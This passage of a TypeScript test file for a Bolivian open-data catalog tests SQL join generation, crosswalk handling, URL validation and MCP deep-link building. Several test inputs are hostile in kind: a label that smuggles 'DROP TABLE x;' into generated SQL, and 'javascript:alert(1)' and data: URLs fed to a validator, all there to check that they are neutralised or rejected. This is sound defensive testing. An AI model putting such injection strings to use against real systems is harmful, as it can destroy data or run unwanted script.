      target_iri: null,
      target_label: null,
    },
    {
      edge_id: "e2",
      bundle_slug: "financial-entities",
      source_node_key: "financial-entities:variables/cod_departamento",
      edge_kind: "semantic",
      predicate: "skos:exactMatch",
      target_kind: "sibling_bundle",
      target_node_key: "ine-dpa:departamentos",
      target_iri: null,
      target_label: null,
    },
    {
      edge_id: "e3",
      bundle_slug: "delitos-fiscalia",
      source_node_key: "delitos-fiscalia:variables/hecho_departamento",
      edge_kind: "semantic",
      predicate: "skos:closeMatch",
      target_kind: "sibling_bundle",
      target_node_key: "ine-dpa:departamentos",
      target_iri: null,
      target_label: null,
    },
    {
      edge_id: "e4",
      bundle_slug: "oil-stations",
      source_node_key: "oil-stations:variables/id_departamento",
      edge_kind: "semantic",
      predicate: "skos:closeMatch",
      target_kind: "sibling_bundle",
      target_node_key: "ine-dpa:departamentos",
      target_iri: null,
      target_label: null,
    },
    {
      edge_id: "e5",
      bundle_slug: "universities-institutes",
      source_node_key: "universities-institutes:variables/departamento_id",
      edge_kind: "semantic",
      predicate: "skos:closeMatch",
      target_kind: "sibling_bundle",
      target_node_key: "ine-dpa:departamentos",
      target_iri: null,
      target_label: null,
    },
    {
      edge_id: "e6",
      bundle_slug: "ine-dpa",
      source_node_key: "ine-dpa:crosswalks/nombres_a_ine",
      edge_kind: "semantic",
      predicate: "skos:related",
      target_kind: "internal",
      target_node_key: "ine-dpa:departamentos",
      target_iri: null,
      target_label: null,
    },
  ];

  const cwPreview: PreviewItem = {
    node_key: "ine-dpa:crosswalks/nombres_a_ine",
    source_rel_path: "crosswalks/nombres_a_ine.csv",
    columns: [
      { name: "source_code", logical_type: "string" },
      { name: "target_code", logical_type: "string" },
      { name: "cardinality", logical_type: "string" },
    ],
    rows: [
      ["LA PAZ", "02", "1:1"],
      ["POTOSI", "05", "1:1"],
      ["POTOSÍ", "05", "1:1"],
    ],
    rows_sampled: 3,
    truncated: false,
  };

  it("classifies exact, textual crosswalk, and blocks integer closeMatch from string crosswalk", () => {
    const cwMap = new Map<string, PreviewItem | null>([
      ["ine-dpa:crosswalks/nombres_a_ine", cwPreview],
    ]);
    const suggestions = findJoinSuggestions("ine-dpa:departamentos", nodes, vars, edges, cwMap);
    const byTarget = new Map(suggestions.map((s) => [s.targetNodeKey, s]));

    expect(byTarget.get("financial-entities:dataset")?.mode).toBe("exact");
    expect(byTarget.get("financial-entities:dataset")?.strictAllowed).toBe(true);

    const delitos = byTarget.get("delitos-fiscalia:dataset");
    expect(delitos?.mode).toBe("crosswalk");
    expect(delitos?.strictAllowed).toBe(true);
    expect(delitos?.crosswalkNodeKey).toBe("ine-dpa:crosswalks/nombres_a_ine");

    // Integer closeMatch variables MUST stay strictAllowed: false (textual crosswalk ineligible)
    expect(byTarget.get("oil-stations:dataset")?.mode).toBe("close_match_requires_opt_in");
    expect(byTarget.get("oil-stations:dataset")?.strictAllowed).toBe(false);
    expect(byTarget.get("oil-stations:dataset")?.crosswalkNodeKey).toBeNull();

    const uni = byTarget.get("universities-institutes:dataset");
    expect(uni?.mode).toBe("close_match_requires_opt_in");
    expect(uni?.strictAllowed).toBe(false);
    expect(uni?.targetResourceName).toBe("institutos_carreras");

    // SQL generation for 2-hop Crosswalk + human-readable shared concept filter (without memorizing code 02)
    const sql = buildJoinSql(delitos!, "ine_dpa", "delitos_fiscalia");
    expect(sql).toContain('JOIN "cw_right" cw');
    expect(sql).toContain(
      'UPPER(TRIM(CAST(b."hecho_departamento" AS VARCHAR))) = UPPER(TRIM(CAST(cw.source_code AS VARCHAR)))'
    );

    const deptPreview: PreviewItem = {
      node_key: "ine-dpa:departamentos",
      source_rel_path: "departamentos.csv",
      columns: [
        { name: "codigo_ine", logical_type: "string" },
        { name: "departamento", logical_type: "string" },
      ],
      rows: [
        ["02", "La Paz"],
        ["05", "Potosí"],
      ],
      rows_sampled: 2,
      truncated: false,
    };
    const sharedConcepts = extractSharedConcepts(
      "ine-dpa:departamentos",
      deptPreview,
      nodes,
      edges,
      cwMap
    );
    const laPaz = sharedConcepts.find((c) => c.code === "02");
    expect(laPaz?.label).toBe("Departamento de La Paz");
    expect(laPaz?.aliases).toContain("LA PAZ");

    const conceptSql = buildJoinSql(delitos!, "ine_dpa", "delitos_fiscalia", {
      code: laPaz!.code,
      label: "Departamento de La Paz\nDROP TABLE x;",
    });
    expect(conceptSql).toContain("'Departamento de La Paz DROP TABLE x;' AS concepto_compartido");
    expect(conceptSql).toContain("WHERE UPPER(TRIM(CAST(cw.target_code AS VARCHAR))) = UPPER(TRIM('02'))");
    expect(() =>
      validateSafeSql(conceptSql, new Set(["ine_dpa", "delitos_fiscalia", "cw_right"]))
    ).not.toThrow();

    // Exact string join normalizes with UPPER(TRIM(...))
    const fin = byTarget.get("financial-entities:dataset")!;
    const exactStringSql = buildJoinSql(fin, "ine_dpa", "financial_entities", {
      code: "02",
      label: "Departamento de La Paz",
    });
    expect(exactStringSql).toContain("= UPPER(TRIM('02'))");

    // Exact numeric join zero-pads unpadded code "2" -> "02"
    const numericExactSql = buildJoinSql(
      { ...fin, sourceFieldType: "integer" },
      "financial_entities",
      "ine_dpa",
      {
        code: "2",
        label: "Departamento de La Paz",
      }
    );
    expect(numericExactSql).toContain("= '02'");

    // Aggregated contextual subquery (CTEs) prevents N×M fan-out and maps human concept labels
    const aggSql = buildJoinSql(delitos!, "ine_dpa", "delitos_fiscalia", {
      strategy: "aggregated",
      sharedConcepts,
      leftMetricField: "poblacion_2024",
    });
    expect(aggSql).toContain("WITH left_ctx AS (");
    expect(aggSql).toContain("right_ctx AS (");
    expect(aggSql).toContain("FULL OUTER JOIN right_ctx r ON l.concepto_clave = r.concepto_clave");
    expect(aggSql).toContain("WHEN '02' THEN 'Departamento de La Paz'");
    expect(aggSql).toContain('SUM(TRY_CAST(a."poblacion_2024" AS DOUBLE))');
    expect(() =>
      validateSafeSql(aggSql, new Set(["ine_dpa", "delitos_fiscalia", "cw_right"]))
    ).not.toThrow();

    // Restricted Crosswalk (L2/NON_PUBLIC) MUST be skipped
    const restrictedNodes = nodes.map((n) =>
      n.node_key === "ine-dpa:crosswalks/nombres_a_ine"
        ? { ...n, access_tier_hint: "L2" as const, access_rights: "NON_PUBLIC" as const }
        : n
    );
    const restrictedSuggestions = findJoinSuggestions(
      "ine-dpa:departamentos",
      restrictedNodes,
      vars,
      edges,
      cwMap
    );
    const delitosRestricted = restrictedSuggestions.find(
      (s) => s.targetNodeKey === "delitos-fiscalia:dataset"
    );
    expect(delitosRestricted?.strictAllowed).toBe(false);
    expect(delitosRestricted?.crosswalkNodeKey).toBeNull();
  });

  it("resolves multi-resource distribution URL matching resource_name and .parquet fallback", () => {
    const doc = {
      distributions: [
        { name: "universidades", ref: "https://example.org/universidades.csv", media_type: "text/csv" },
        { name: "institutos_carreras", ref: "https://example.org/institutos.csv", media_type: "text/csv" },
      ],
      access_descriptor: {
        resources: [
          { id: "universidades", access_kind: "tabular", distribution_ref: "https://example.org/universidades.csv" },
          { id: "institutos_carreras", access_kind: "tabular", distribution_ref: "https://example.org/institutos.csv" },
        ],
      },
    } as unknown as DocItem;

    const res = resolveDistributionUrlForResource(doc, "institutos_carreras");
    expect(res.url).toBe("https://example.org/institutos.csv");
    expect(res.allAllowedUrls).toHaveLength(2);

    const parquetDoc = {
      distributions: [
        {
          name: "elecciones",
          ref: "https://raw.githubusercontent.com/org/repo/main/elecciones.parquet",
          media_type: "application/vnd.apache.parquet",
        },
      ],
      access_descriptor: { resources: [] },
    } as unknown as DocItem;
    expect(resolveDistributionUrlForResource(parquetDoc, null).url).toBe(
      "https://raw.githubusercontent.com/org/repo/main/elecciones.parquet"
    );
  });

  it("validates HTTPS URLs strictly and builds safe MCP deep-links and fork-safe client snippets", () => {
    expect(isSafeHttpsUrl("https://mcp-datos-bo.andreschirinos.com/mcp")).toBe(true);
    expect(isSafeHttpsUrl("http://mcp-datos-bo.andreschirinos.com/mcp")).toBe(false);
    expect(isSafeHttpsUrl("javascript:alert(1)")).toBe(false);
    expect(isSafeHttpsUrl("data:text/html,hi")).toBe(false);
    expect(isSafeHttpsUrl("https://user:pass@mcp-datos-bo.andreschirinos.com/mcp")).toBe(false);

    // Invalid non-empty mcpUrl returns null even if localCommand is passed
    expect(
      buildCursorDeepLink({
        name: "datos-bo",
        mcpUrl: "http://insecure.local/mcp",
        localCommand: { command: "uvx", args: ["datos-bo", "mcp"] },
      })
    ).toBeNull();
    expect(
      buildVsCodeDeepLink({
        name: "datos-bo",
        mcpUrl: "javascript:alert(1)",
        localCommand: { command: "uvx", args: ["datos-bo", "mcp"] },
      })
    ).toBeNull();

    // Valid remote HTTPS URL produces verified Cursor and VS Code install deep-links
    const cursorRemote = buildCursorDeepLink({
      name: "datos-bolivia",
      mcpUrl: "https://mcp-datos-bo.andreschirinos.com/mcp",
    });
    expect(cursorRemote).toMatch(/^cursor:\/\/anysphere\.cursor-deeplink\/mcp\/install\?name=datos-bolivia&config=/);
    const vscodeRemote = buildVsCodeDeepLink({
      name: "datos-bolivia",
      mcpUrl: "https://mcp-datos-bo.andreschirinos.com/mcp",
    });
    expect(vscodeRemote).toMatch(/^vscode:mcp\/install\?/);
    expect(decodeURIComponent(vscodeRemote!.split("?")[1])).toContain('"type":"http"');

    // Fork with empty mcpUrl hides all remote endpoints while keeping llms.txt and local datos-bo mcp
    const forkSnippets = buildClientSnippets({
      siteTitle: "Catálogo Municipal",
      catalogUrl: "https://mi-org.github.io/mi-catalogo/",
      mcpUrl: "",
      repositoryUrl: "https://github.com/mi-org/mi-catalogo",
    });
    expect(forkSnippets.hasRemoteMcp).toBe(false);
    expect(forkSnippets.remoteMcpUrl).toBeNull();
    expect(forkSnippets.cursorRemoteDeepLink).toBeNull();
    expect(forkSnippets.vscodeRemoteDeepLink).toBeNull();
    expect(forkSnippets.claudeWebSteps).toBeNull();
    expect(forkSnippets.chatgptWebSteps).toBeNull();
    expect(forkSnippets.claudeWebUrl).toBeNull();
    expect(forkSnippets.chatgptWebUrl).toBeNull();
    expect(forkSnippets.geminiWebUrl).toBe("https://gemini.google.com/customize/connectors");
    expect(forkSnippets.llmsTxtUrl).toBe("https://mi-org.github.io/mi-catalogo/llms.txt");

    const liveSnippets = buildClientSnippets({
      siteTitle: "Datos Bolivia",
      catalogUrl: "https://andreschirinos.com/datos-bo",
      mcpUrl: "https://mcp-datos-bo.andreschirinos.com/mcp",
      repositoryUrl: "https://github.com/andres-chirinos/datos-bo",
    });
    expect(liveSnippets.hasRemoteMcp).toBe(true);
    expect(liveSnippets.claudeWebUrl).toBe("https://claude.ai/settings/connectors");
    expect(liveSnippets.chatgptWebUrl).toBe("https://chatgpt.com/#settings/Connectors");
    expect(liveSnippets.geminiWebUrl).toBe("https://gemini.google.com/customize/connectors");
    expect(liveSnippets.geminiWebSteps).toContain("customize/connectors");
    expect(forkSnippets.antigravityJson).toContain("DATOS_BO_CATALOG_URL");
    expect(forkSnippets.prePypiFallbackCmd).toContain("andres-chirinos/odkn.git@03e9f60");
    expect(forkSnippets.prePypiFallbackCmd).toContain("mi-org/mi-catalogo.git");
  });
});

import {
  findConceptByCodeOrQuery,
  getClassificationBadgesForView,
  getClassificationMatchingNodeKeys,
  getConceptSituation,
  getJoinPairsForConcept,
  getViewsForClassificationOrConcept,
  joinGraphConceptsToSharedOptions,
  listEntityClassifications,
  searchConceptsInClassification,
  shortClassificationLabel,
} from "../entityCoverage";
import type { JoinGraph } from "../../types/catalog";

describe("entityCoverage (join_graph.json entity/municipality lookup & filtering)", () => {
  const SAMPLE_JOIN_GRAPH: JoinGraph = {
    schema_version: "1.0.0",
    generated_at: "2026-12-09T00:00:00Z",
    classifications: {
      "dolares:classifications/monedas": {
        title: "Monedas y Activos de Referencia",
        bundle_slug: "dolares",
        datasets: [
          {
            node_key: "dolares:dataset",
            bundle_slug: "dolares",
            title: "Tipo de Cambio Paralelo",
            okf_type: "Dataset",
            field_name: "moneda",
            resource_name: "dolares",
            predicate: "skos:exactMatch",
            mode: "exact",
            crosswalk_node_key: null,
            coverage_mode: "observed",
          },
        ],
        views: [],
        concepts: [
          {
            code: "BOB",
            canonical_name: "Boliviano",
            label: "Boliviano",
            aliases: ["Bs", "BOB", "Bolivianos"],
            present_in: [
              {
                node_key: "dolares:dataset",
                bundle_slug: "dolares",
                title: "Tipo de Cambio Paralelo",
                field_name: "moneda",
                coverage_mode: "observed",
                observed_rows: 120,
              },
            ],
            view_node_keys: [],
            coverage: {
              observed_datasets: 1,
              declared_datasets: 0,
              total_datasets: 1,
              total_observed_rows: 120,
              total_views: 0,
            },
          },
        ],
      },
      "ine-dpa:municipios": {
        title: "Municipios de Bolivia (INE DPA)",
        bundle_slug: "ine-dpa",
        datasets: [
          {
            node_key: "ine-dpa:municipios",
            bundle_slug: "ine-dpa",
            title: "Municipios de Bolivia",
            okf_type: "Classification",
            field_name: "codigo_ine",
            resource_name: "municipios",
            predicate: "skos:exactMatch",
            mode: "exact",
            crosswalk_node_key: null,
            coverage_mode: "observed",
          },
          {
            node_key: "bo-mortalidad:dataset",
            bundle_slug: "bo-mortalidad",
            title: "Mortalidad Municipal (Bolivia)",
            okf_type: "Dataset",
            field_name: "cod_ine",
            resource_name: "mortalidad",
            predicate: "skos:exactMatch",
            mode: "exact",
            crosswalk_node_key: null,
            coverage_mode: "observed",
          },
          {
            node_key: "presupuesto-abierto:dataset",
            bundle_slug: "presupuesto-abierto",
            title: "Presupuesto Público Municipal",
            okf_type: "Dataset",
            field_name: "municipio",
            resource_name: "presupuesto",
            predicate: "skos:closeMatch",
            mode: "crosswalk",
            crosswalk_node_key: "ine-dpa:crosswalks/municipios_a_ine",
            coverage_mode: "declared",
          },
        ],
        views: [
          {
            node_key: "bo-mortalidad:views/mortalidad_por_municipio",
            bundle_slug: "bo-mortalidad",
            title: "Mortalidad por Municipio",
            source_node_keys: ["bo-mortalidad:dataset"],
            is_cross_dataset: false,
          },
          {
            node_key: "ine-dpa:views/cruce_municipios_mortalidad",
            bundle_slug: "ine-dpa",
            title: "Cruce Población vs Mortalidad Municipal",
            source_node_keys: ["ine-dpa:municipios", "bo-mortalidad:dataset"],
            is_cross_dataset: true,
          },
        ],
        concepts: [
          {
            code: "020101",
            canonical_name: "La Paz",
            label: "Municipio de La Paz",
            aliases: ["La Paz", "LA PAZ", "Nuestra Señora de La Paz"],
            present_in: [
              {
                node_key: "bo-mortalidad:dataset",
                bundle_slug: "bo-mortalidad",
                title: "Mortalidad Municipal (Bolivia)",
                field_name: "cod_ine",
                coverage_mode: "observed",
                observed_rows: 48,
              },
              {
                node_key: "ine-dpa:municipios",
                bundle_slug: "ine-dpa",
                title: "Municipios de Bolivia",
                field_name: "codigo_ine",
                coverage_mode: "observed",
                observed_rows: 1,
              },
              {
                node_key: "presupuesto-abierto:dataset",
                bundle_slug: "presupuesto-abierto",
                title: "Presupuesto Público Municipal",
                field_name: "municipio",
                coverage_mode: "declared",
                observed_rows: null,
              },
            ],
            view_node_keys: [
              "bo-mortalidad:views/mortalidad_por_municipio",
              "ine-dpa:views/cruce_municipios_mortalidad",
            ],
            coverage: {
              observed_datasets: 2,
              declared_datasets: 1,
              total_datasets: 3,
              total_observed_rows: 49,
              total_views: 2,
            },
          },
          {
            code: "050101",
            canonical_name: "Potosí",
            label: "Municipio de Potosí",
            aliases: ["Potosí", "POTOSI"],
            present_in: [
              {
                node_key: "ine-dpa:municipios",
                bundle_slug: "ine-dpa",
                title: "Municipios de Bolivia",
                field_name: "codigo_ine",
                coverage_mode: "observed",
                observed_rows: 1,
              },
            ],
            view_node_keys: ["ine-dpa:views/cruce_municipios_mortalidad"],
            coverage: {
              observed_datasets: 1,
              declared_datasets: 0,
              total_datasets: 1,
              total_observed_rows: 1,
              total_views: 1,
            },
          },
        ],
      },
    },
    pairs: [
      {
        classification: "ine-dpa:municipios",
        source_node_key: "ine-dpa:municipios",
        target_node_key: "bo-mortalidad:dataset",
        mode: "exact",
        strict_allowed: true,
      },
      {
        classification: "ine-dpa:municipios",
        source_node_key: "bo-mortalidad:dataset",
        target_node_key: "ine-dpa:municipios",
        mode: "exact",
        strict_allowed: true,
      },
    ],
  };

  it("prioritizes Municipios first and supports accent-insensitive Spanish concept search", () => {
    expect(listEntityClassifications(null)).toEqual([]);
    const list = listEntityClassifications(SAMPLE_JOIN_GRAPH);
    expect(list.map((c) => c.shortLabel)).toEqual(["Municipios", "Monedas"]);
    expect(list[0].datasetCount).toBe(3);
    expect(list[0].viewCount).toBe(2);

    // Accent-insensitive search & code lookup
    const byAccent = searchConceptsInClassification(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios", "potosi");
    expect(byAccent).toHaveLength(1);
    expect(byAccent[0].code).toBe("050101");

    const byCode = searchConceptsInClassification(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios", "020101");
    expect(byCode).toHaveLength(1);
    expect(byCode[0].canonical_name).toBe("La Paz");

    // Zero-padded code resolution
    expect(findConceptByCodeOrQuery(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios", "20101")?.code).toBe(
      "020101"
    );
    expect(findConceptByCodeOrQuery(SAMPLE_JOIN_GRAPH, "dolares:classifications/monedas", "bs")?.code).toBe(
      "BOB"
    );
    expect(shortClassificationLabel("datos-gob-bo:classifications/entidades_publicas")).toBe(
      "Entidades públicas"
    );
    expect(shortClassificationLabel("ine-dpa:provincias")).toBe("Provincias");
  });

  it("computes observed vs declared situation, prioritizes cross-dataset views, and scopes CatalogSearchEngine", () => {
    const sit = getConceptSituation(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios", "020101");
    expect(sit).not.toBeNull();
    expect(sit!.counts).toEqual({
      observedDatasets: 2,
      declaredDatasets: 1,
      totalDatasets: 3,
      totalObservedRows: 49,
      totalViews: 2,
      crossDatasetViews: 1,
    });
    // Observed datasets sorted by observed_rows DESC before declared
    expect(sit!.datasets.map((d) => d.node_key)).toEqual([
      "bo-mortalidad:dataset",
      "ine-dpa:municipios",
      "presupuesto-abierto:dataset",
    ]);
    // Cross-dataset view sorted first
    expect(sit!.views[0].node_key).toBe("ine-dpa:views/cruce_municipios_mortalidad");
    expect(sit!.datasetPresenceByNodeKey.get("bo-mortalidad:dataset")?.observed_rows).toBe(48);
    expect(sit!.datasetPresenceByNodeKey.get("presupuesto-abierto:dataset")?.coverage_mode).toBe(
      "declared"
    );

    // Deduplicated join pairs for concept
    const pairs = getJoinPairsForConcept(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios", "020101");
    expect(pairs).toHaveLength(1);

    // View badges & concept view filter
    const badges = getClassificationBadgesForView(
      SAMPLE_JOIN_GRAPH,
      "ine-dpa:views/cruce_municipios_mortalidad"
    );
    expect(badges).toHaveLength(1);
    expect(badges[0].isCrossDataset).toBe(true);
    expect(badges[0].shortLabel).toBe("Municipios");

    const potosiViews = getViewsForClassificationOrConcept(
      SAMPLE_JOIN_GRAPH,
      "ine-dpa:municipios",
      "050101"
    );
    expect(potosiViews.map((v) => v.node_key)).toEqual(["ine-dpa:views/cruce_municipios_mortalidad"]);

    // SharedConceptOption adapter
    expect(joinGraphConceptsToSharedOptions(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios")).toHaveLength(2);

    // Scoped CatalogSearchEngine filtering by allowedNodeKeys
    const muniNodes: CatalogNodeRow[] = [
      { ...SAMPLE_NODES[0], node_key: "bo-mortalidad:dataset", bundle_slug: "bo-mortalidad", title: "Mortalidad Municipal" },
      { ...SAMPLE_NODES[1], node_key: "ine-dpa:views/cruce_municipios_mortalidad", bundle_slug: "ine-dpa", title: "Cruce Municipal" },
      { ...SAMPLE_NODES[0], node_key: "bcb-semanal:dataset", bundle_slug: "bcb-semanal", title: "Reservas BCB" },
    ];
    const engine = new CatalogSearchEngine(SAMPLE_BUNDLES, muniNodes);
    const allowed = getClassificationMatchingNodeKeys(SAMPLE_JOIN_GRAPH, "ine-dpa:municipios", "020101");
    const filtered = engine.search("", { allowedNodeKeys: allowed });
    expect(filtered.total).toBe(2);
    expect(filtered.hits.map((h) => h.node?.node_key).sort()).toEqual([
      "bo-mortalidad:dataset",
      "ine-dpa:views/cruce_municipios_mortalidad",
    ]);
    expect(filtered.facets.entity_type["Dataset"]).toBe(1);
    expect(filtered.facets.entity_type["View"]).toBe(1);
  });

  it("gracefully degrades on legacy join_graph.json missing present_in/datasets/views", () => {
    const legacy: JoinGraph = {
      schema_version: "1.0.0",
      classifications: {
        "ine-dpa:departamentos": {
          title: "Departamentos",
          concepts: [
            {
              code: "02",
              canonical_name: "La Paz",
              label: "Departamento de La Paz",
              aliases: ["LPZ"],
            },
          ],
        },
      },
      pairs: [
        {
          classification: "ine-dpa:departamentos",
          source_node_key: "ine-dpa:departamentos",
          target_node_key: "financial-entities:dataset",
          target_title: "Entidades Financieras",
          mode: "exact",
          strict_allowed: true,
        },
      ],
    };
    const sit = getConceptSituation(legacy, "ine-dpa:departamentos", "02");
    expect(sit).not.toBeNull();
    expect(sit!.counts.declaredDatasets).toBe(2);
    expect(sit!.counts.observedDatasets).toBe(0);
    expect(sit!.counts.totalViews).toBe(0);
  });

  it("distinguishes L0, L1, L2, and L3 access tier badges with jargon-free Layer-1 labels while preserving Layer-2 technicalCode", () => {
    expect(describeAccessTier("L0", "PUBLIC").label).toBe("Datos públicos abiertos");
    expect(describeAccessTier("L0", "PUBLIC").technicalCode).toBe("L0 · PUBLIC");
    expect(describeAccessTier("L1", "RESTRICTED").label).toBe("Acceso con registro");
    expect(describeAccessTier("L1", "RESTRICTED").technicalCode).toBe("L1 · RESTRICTED");
    expect(describeAccessTier("L2", "NON_PUBLIC").label).toBe("Acceso institucional acordado");
    expect(describeAccessTier("L2", "NON_PUBLIC").technicalCode).toBe("L2 · NON_PUBLIC");
    expect(describeAccessTier("L3", "NON_PUBLIC").label).toBe("Solo ficha descriptiva");
    expect(describeAccessTier(null, "NON_PUBLIC").label).toBe("Solo ficha descriptiva");
  });

  it("describes all 7 precomputed chart kinds and formats compact Spanish values", () => {
    expect(describeChartKindEs("line")).toBe("Serie temporal");
    expect(describeChartKindEs("area")).toBe("Área histórica");
    expect(describeChartKindEs("map")).toBe("Mapa de Bolivia");
    expect(describeChartKindEs("scatter", true)).toBe("Dispersión · cruce");
    expect(describeChartKindEs("donut")).toBe("Composición");
    expect(describeChartKindEs("bar")).toBe("Columnas");
    expect(describeChartKindEs("hbar", true)).toBe("Ranking · cruce");
    expect(formatCompactEs(3_115_386)).toBe("3.1M");
    expect(formatCompactEs(125_073)).toBe("125k");
    expect(formatCompactEs(19.6369)).toBe("19.6");
  });
});
